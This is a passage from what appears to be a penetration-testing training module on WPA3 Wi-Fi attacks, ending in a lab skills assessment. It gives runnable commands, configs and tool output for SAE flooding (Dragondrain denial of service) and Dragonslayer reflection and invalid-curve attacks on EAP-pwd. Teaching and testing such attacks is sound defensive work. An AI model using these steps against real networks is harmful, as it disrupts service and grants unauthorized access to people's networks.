As with the earlier scenarios, we refer back to our Airodump-ng session in the first terminal. 

```shell
sudo airodump-ng -c 1 --bssid 02:00:00:00:00:00 wlan0mon

 CH  3 ][ Elapsed: 18 s ][ xxxx-xx-xx xx:xx ][ PMKID found: 02:00:00:00:00:00

 BSSID              PWR RXQ  Beacons    #Data, #/s  CH   MB   ENC CIPHER  AUTH ESSID

 02:00:00:00:00:00    0 100      197      135   15   1  324   WPA3 CCMP   SAE  HTB-WPAtomic  

 BSSID              STATION            PWR   Rate    Lost    Frames  Notes  Probes

 02:00:00:00:00:00  0e:fc:d0:82:d6:95  -24    6e-24      0      211  PMKID                    
```

If we observe a captured PMKID or WPA-handshake, this indicates that connected clients were successfully disconnected from the target network, validating that this vulnerability is applicable.


---

### 4. Simultaneous Authentication of Equals Flooding

When examining Simultaneous Authentication of Equals (SAE) as an authentication protocol, researchers have identified that it requires a significant amount of computation during the handshake process. With knowledge of the PSK, this property can be abused: by repeatedly forcing re-authentication attempts, an attacker can drain the resources of an access point or mesh network node until it becomes unstable or crashes. This attack is often referred to as SAE Flooding or Dragonblood DoS.

To begin, we once again monitor our target AP with Airodump-ng, keeping an eye on client behavior during the attack.

```shell
sudo airodump-ng -c 1 --bssid 02:00:00:00:00:00 wlan0mon

 CH  3 ][ Elapsed: 18 s ][ xxxx-xx-xx xx:xx 

 BSSID              PWR RXQ  Beacons    #Data, #/s  CH   MB   ENC CIPHER  AUTH ESSID

 02:00:00:00:00:00    0 100      197      135   15   1  324   WPA3 CCMP   SAE  HTB-WPAtomic    

 BSSID              STATION            PWR   Rate    Lost    Frames  Notes  Probes

 02:00:00:00:00:00  0e:fc:d0:82:d6:95  -24    6e-24      0      211                      
```

Next, we configure our supplicant file to connect to the target network. For SAE flooding tests, we specify the recovered PSK and the correct ESSID. If testing against a mesh network’s backhaul band, we would set the ESSID to match the ad-hoc backhaul configuration.

```config
ctrl_interface=/var/run/wpa_supplicant

network={
    ssid="HTB-WPAtomic"
    proto=RSN
    key_mgmt=SAE
    pairwise=CCMP
    group=CCMP
    psk="basketball"
    ieee80211w=2
}
```

This configuration establishes a valid SAE connection, which will then be leveraged by the flooding test.

Once the supplicant configuration file is completed and saved, we can initiate the SAE Flooding test. As with previous examples, we use the run.py script, specifying our wireless interface and the name of the test module:

```shell
sudo python3 run.py wlan0 "dos-sae-flood"
```


After running the SAE Flooding test, we may begin to notice a stalling effect with the SAE commit frames. This behavior suggests that the access point’s resources have been drained, a condition commonly referred to as Dragondrain.

However, this stalling alone is not always sufficient to conclude that the AP has fully crashed. To validate whether the DoS condition is successfully achieved, we can apply three additional checks:

- `Loss of connectivity` – We are no longer able to connect to the AP.
- `AP reset` – The access point reboots unexpectedly, often observable by a temporary disappearance from Airodump-ng.
- `Frame inactivity` – The frame count within our Airodump-ng monitoring session stops increasing for an extended period of time.

If one or more of these indicators are observed, it confirms that the target AP is indeed vulnerable to SAE resource exhaustion (Dragondrain).


<div class="alert alert-primary fade show" role="alert">
  <i class="mdi mdi-information-outline mr-2"></i> <b>Note:</b> In the lab environment, the AP is vulnerable to PMF deauthentication attack performed using the WPA3-Attacks-IDS script.
</div>

---

## Moving On

Most of the DoS attacks demonstrated in this section are effective primarily when a new client joins the network or when an existing client reconnects.

- If a client is already stably associated, some attacks may not immediately disrupt their session.
- However, once the target client attempts to reauthenticate (e.g., after roaming, reconnecting, or being forced off the AP), the attack conditions are triggered and the vulnerability becomes observable.

In the next section, we will shift our focus from WPA3-Personal (SAE) to WPA3-Enterprise. While WPA3-Enterprise is designed to provide stronger authentication and encryption using 802.1X and EAP methods, certain implementations can still introduce weaknesses.


# Enterprise Overview & Attacks

---

While WPA3 introduced meaningful improvements for personal Wi-Fi security, its impact on enterprise networks has been far less significant. Beyond an optional 192-bit security mode, WPA3-Enterprise largely mirrors WPA2-Enterprise. Its most notable addition is Protected Management Frames (PMF), which can be configured as optional or mandatory. Aside from this, the protocol introduces no substantial advancements.

However, research by [Mathy Vanhoef](https://twitter.com/vanhoefm) and [Eyal Ronen](https://eyalro.net/) has revealed critical weaknesses in enterprise deployments, particularly those using the `EAP-pwd` authentication method. EAP-pwd relies on the Dragonfly handshake, the same key exchange mechanism used in WPA3-Personal. Unfortunately, improper implementations of Dragonfly have opened the door to several attack vectors. For example, adversaries can exploit these flaws to recover user passwords or in some cases, even impersonate legitimate users without knowing their credentials. Although EAP-pwd is not widely adopted in practice, the vulnerabilities highlight the dangers of misconfiguring or incorrectly implementing WPA3 features in enterprise environments. These weaknesses underscore that while WPA3-Enterprise appears to promise stronger security on paper, its real-world resilience still depends heavily on proper implementation.

---

## Performing the Attack

We can use [Dragonslayer](https://github.com/vanhoefm/dragonslayer), an experimental tool designed to evaluate WPA3’s SAE and EAP-pwd implementations for potential vulnerabilities. The tool supports multiple attack modes, which are selected using the -a parameter:

- `-a 0` → Performs a reflection attack against WPA3’s SAE or EAP-pwd.
- `-a 1` → Executes the invalid curve attack targeting EAP-pwd.
- `-a 2` → Launches a second, highly experimental variant of the invalid curve attack against EAP-pwd.
- `-a 3` → Attempts the zero-scalar attack against WPA3’s SAE.

The Dragonslayer directory includes two wrapper scripts:

- `dragonslayer-client.sh`
- `dragonslayer-server.sh`

These scripts simplify launching client or server side tests. To increase verbosity and obtain more detailed debug information, we can append the `-d` or `-dd` parameter when running the tool.

---

### 1. Reflection attack

To test whether an EAP-pwd server is vulnerable to a `reflection attack`, we first modify the `client.conf` file located in the dragonslayer directory. The `SSID` should be updated to match the target access point, while the password can be set to any placeholder value, since it does not affect the attack.

```config
network={
	ssid="dragonblood"
	identity="bob"
	key_mgmt=WPA-EAP
	eap=PWD
	password="unknown password"
}
```

Once the configuration file is prepared, we execute the `dragonslayer-client.sh` script with the `-a 0` parameter to perform the reflection attack. We must also specify the wireless interface to use by adding the `-i` parameter. For example:

```shell
sudo ./dragonslayer-client.sh -i wlp2s0 -a 0

Successfully initialized wpa_supplicant
wlp2s0: CTRL-EVENT-REGDOM-CHANGE init=DRIVER type=WORLD
wlp2s0: CTRL-EVENT-REGDOM-CHANGE init=DRIVER type=COUNTRY alpha2=US
wlp2s0: SME: Trying to authenticate with 38:2c:4a:c1:69:c0 (SSID='dragonblood' freq=5180 MHz)
wlp2s0: Trying to associate with 38:2c:4a:c1:69:c0 (SSID='dragonblood' freq=5180 MHz)
wlp2s0: Associated with 38:2c:4a:c1:69:c0
wlp2s0: CTRL-EVENT-SUBNET-STATUS-UPDATE status=0
wlp2s0: CTRL-EVENT-EAP-STARTED EAP authentication started
wlp2s0: CTRL-EVENT-EAP-PROPOSED-METHOD vendor=0 method=52
wlp2s0: CTRL-EVENT-EAP-METHOD EAP vendor 0 method 52 (PWD) selected
EAP-PWD (peer): server sent id of - hexdump_ascii(len=21):
     74 68 65 73 65 72 76 65 72 40 65 78 61 6d 70 6c   theserver@exampl
     65 2e 63 6f 6d                                    e.com           
EAP-pwd: provisioned group 19
[03:22:11] 38:2c:4a:c1:69:c0: Reflected server scalar and element in commit frame
[03:22:11] 38:2c:4a:c1:69:c0: Skipping verification of recieved confirm value
[03:22:11] 38:2c:4a:c1:69:c0: Reflected confirm value in confirm frame
wlp2s0: CTRL-EVENT-EAP-SUCCESS EAP authentication completed successfully
[03:22:11] 38:2c:4a:c1:69:c0: AP is initiating 4-way handshake => server is vulnerable to reflection attack!
wlp2s0: PMKSA-CACHE-ADDED 38:2c:4a:c1:69:c0 0
[03:22:12] 38:2c:4a:c1:69:c0: AP is initiating 4-way handshake => server is vulnerable to reflection attack!
[03:22:13] 38:2c:4a:c1:69:c0: AP is initiating 4-way handshake => server is vulnerable to reflection attack!
[03:22:14] 38:2c:4a:c1:69:c0: AP is initiating 4-way handshake => server is vulnerable to reflection attack!
```

The tool will display `Server is vulnerable to reflection attack!` if the target is indeed vulnerable. If this message does not appear, we should repeat the attack several times. If the server is never detected as vulnerable after multiple attempts, it can be considered not vulnerable to this specific attack.

---

### 2. Invalid curve attack 

#### Testing the Server

To test whether an EAP-pwd server is vulnerable to a `invalid curve attack`, we first modify the `client.conf` file located in the dragonslayer directory. The `SSID` should be updated to match the target access point, while the password can be set to any placeholder value, since it does not affect the attack.
```config
network={
	ssid="dragonblood"
	identity="bob"
	key_mgmt=WPA-EAP
	eap=PWD
	password="unknown password"
}
```

Once the configuration file is prepared, we execute the `dragonslayer-client.sh` script with the `-a 1` parameter to perform the reflection attack. We must also specify the wireless interface to use by adding the `-i` parameter. For example:

```shell
sudo ./dragonslayer-client.sh -i wlp2s0 -a 1

Successfully initialized wpa_supplicant
wlp2s0: CTRL-EVENT-REGDOM-CHANGE init=DRIVER type=WORLD
wlp2s0: CTRL-EVENT-REGDOM-CHANGE init=DRIVER type=COUNTRY alpha2=US
wlp2s0: SME: Trying to authenticate with 38:2c:4a:c1:69:c0 (SSID='dragonblood' freq=5180 MHz)
wlp2s0: Trying to associate with 38:2c:4a:c1:69:c0 (SSID='dragonblood' freq=5180 MHz)
wlp2s0: Associated with 38:2c:4a:c1:69:c0
wlp2s0: CTRL-EVENT-SUBNET-STATUS-UPDATE status=0
wlp2s0: CTRL-EVENT-EAP-STARTED EAP authentication started
wlp2s0: CTRL-EVENT-EAP-PROPOSED-METHOD vendor=0 method=52
wlp2s0: CTRL-EVENT-EAP-METHOD EAP vendor 0 method 52 (PWD) selected
EAP-PWD (peer): server sent id of - hexdump_ascii(len=21):
     74 68 65 73 65 72 76 65 72 40 65 78 61 6d 70 6c   theserver@exampl
     65 2e 63 6f 6d                                    e.com           
EAP-pwd: provisioned group 19
[03:21:18] 38:2c:4a:c1:69:c0: sending a scalar equal to zero
[03:21:18] 38:2c:4a:c1:69:c0: sending generator of small subgroup as the element
[03:21:18] 38:2c:4a:c1:69:c0: trying to recover session key..
[03:21:18] 38:2c:4a:c1:69:c0: successfully recovered the session key. Server is vulnerable to invalid curve attack!
wlp2s0: CTRL-EVENT-EAP-SUCCESS EAP authentication completed successfully
wlp2s0: PMKSA-CACHE-ADDED 38:2c:4a:c1:69:c0 0
wlp2s0: WPA: Key negotiation completed with 38:2c:4a:c1:69:c0 [PTK=CCMP GTK=CCMP]
wlp2s0: CTRL-EVENT-CONNECTED - Connection to 38:2c:4a:c1:69:c0 completed [id=0 id_str=]
```


If the target EAP-pwd server is vulnerable, the tool will explicitly display: `Server is vulnerable to invalid curve attack!`. If none of the attempts succeed, the server is not vulnerable to this specific attack. In such cases, we can also test using the second (smaller) variant of the `invalid curve attack` by specifying the `-a 2` parameter:


#### Testing the Client

To test whether an EAP-pwd client is vulnerable to `invalid curve attacks`, begin by modifying the `hostapd.conf` file located in the dragonslayer directory. Update the `SSID` to match the target access point while leaving the remaining configuration unchanged.

Next, launch the rogue server by running the `dragonslayer-server.sh` script with the `-a 1` parameter. Once the server is active, connect the target client to this access point to initiate the test.

```shell
sudo ./dragonslayer-server.sh -a 1

Configuration file: hostapd.conf
Using interface wlp2s0 with hwaddr 8a:f5:40:f9:5d:c0 and ssid "dragonblood"
wlp2s0: interface state UNINITIALIZED->ENABLED
wlp2s0: AP-ENABLED 
wlp2s0: STA c4:e9:84:db:fb:7b IEEE 802.11: authenticated
wlp2s0: STA c4:e9:84:db:fb:7b IEEE 802.11: associated (aid 1)
wlp2s0: CTRL-EVENT-EAP-STARTED c4:e9:84:db:fb:7b
wlp2s0: CTRL-EVENT-EAP-PROPOSED-METHOD vendor=0 method=1
wlp2s0: CTRL-EVENT-EAP-PROPOSED-METHOD vendor=0 method=52
EAP-pwd: provisioned group 19
[03:48:15] c4:e9:84:db:fb:7b: sending a scalar equal to zero
[03:48:15] c4:e9:84:db:fb:7b: sending generator of small subgroup as the element
[03:48:15] c4:e9:84:db:fb:7b: configured X-coordinate of subgroup generator as session key
[03:48:15] c4:e9:84:db:fb:7b: Successfully recovered the session key. Client is vulnerable to invalid curve attack!
wlp2s0: CTRL-EVENT-EAP-SUCCESS c4:e9:84:db:fb:7b
wlp2s0: STA c4:e9:84:db:fb:7b WPA: pairwise key handshake completed (RSN)
wlp2s0: AP-STA-CONNECTED c4:e9:84:db:fb:7b
wlp2s0: STA c4:e9:84:db:fb:7b RADIUS: starting accounting session 35BB5B4BB3793544
wlp2s0: STA c4:e9:84:db:fb:7b IEEE 802.1X: authenticated - EAP type: 0 (unknown)
```

The tool will display `Client is vulnerable to invalid curve attack!` if the client is indeed vulnerable. Note that this attack has approximately a 33% chance of failure per attempt. Therefore, if the message does not appear, we should re-run the attack multiple times (i.e., attempt to reconnect with the client). A client can only be considered not vulnerable after several unsuccessful attack attempts.

---


## Conclusion

WPA3 is a complex and robust protocol, and as wireless security testers, we must approach its assessment with care and precision. Exploiting WPA3 networks can sometimes be straightforward, by leveraging weaknesses in the standards themselves. While at other times, it can be computationally and technically demanding.

As researchers continue to uncover new vulnerabilities, the landscape of WPA3 security will evolve, potentially revealing innovative attack vectors or mitigation strategies. Until then, the techniques explored in this module provide practical methods for testing WPA3 networks during penetration tests, helping us identify weaknesses and improve overall wireless security.


#  Attacking WPA3 Wi-Fi Networks - Skills Assessment

---

## Scenario

`Orionexa IT Solutions`, a leader in innovative IT services, has brought you in to perform a wireless penetration test at their corporate office. Confident in their recent deployment of `WPA3`, they're seeking independent validation of their network's resilience against real-world threats. Your task is to evaluate the security of their wireless infrastructure and identify any weaknesses that could lead to unauthorized access or data exposure.

---

## In-Scope Targets

| **SSID** | **Description** |
| --------------|-------------------|-------------------|
| `Orionexa-R&D`    | `Secure wireless network dedicated to research and development teams.` |
| `Orionexa-IT` | `Internal network for IT staff and administrative operations.` |
| `Orionexa-IOT`   | `Segmented network for IoT devices and smart infrastructure.` |



<div class="alert alert-primary fade show" role="alert">
	<i class="mdi mdi-information-outline mr-2"></i> Note: Please wait for 2 minutes after the target spawns before connecting.
</div>
<br>

Apply the skills learned in this module to compromise all Wi-Fi networks present in the client environment and submit the relevant flags to complete the skills assessment.

---


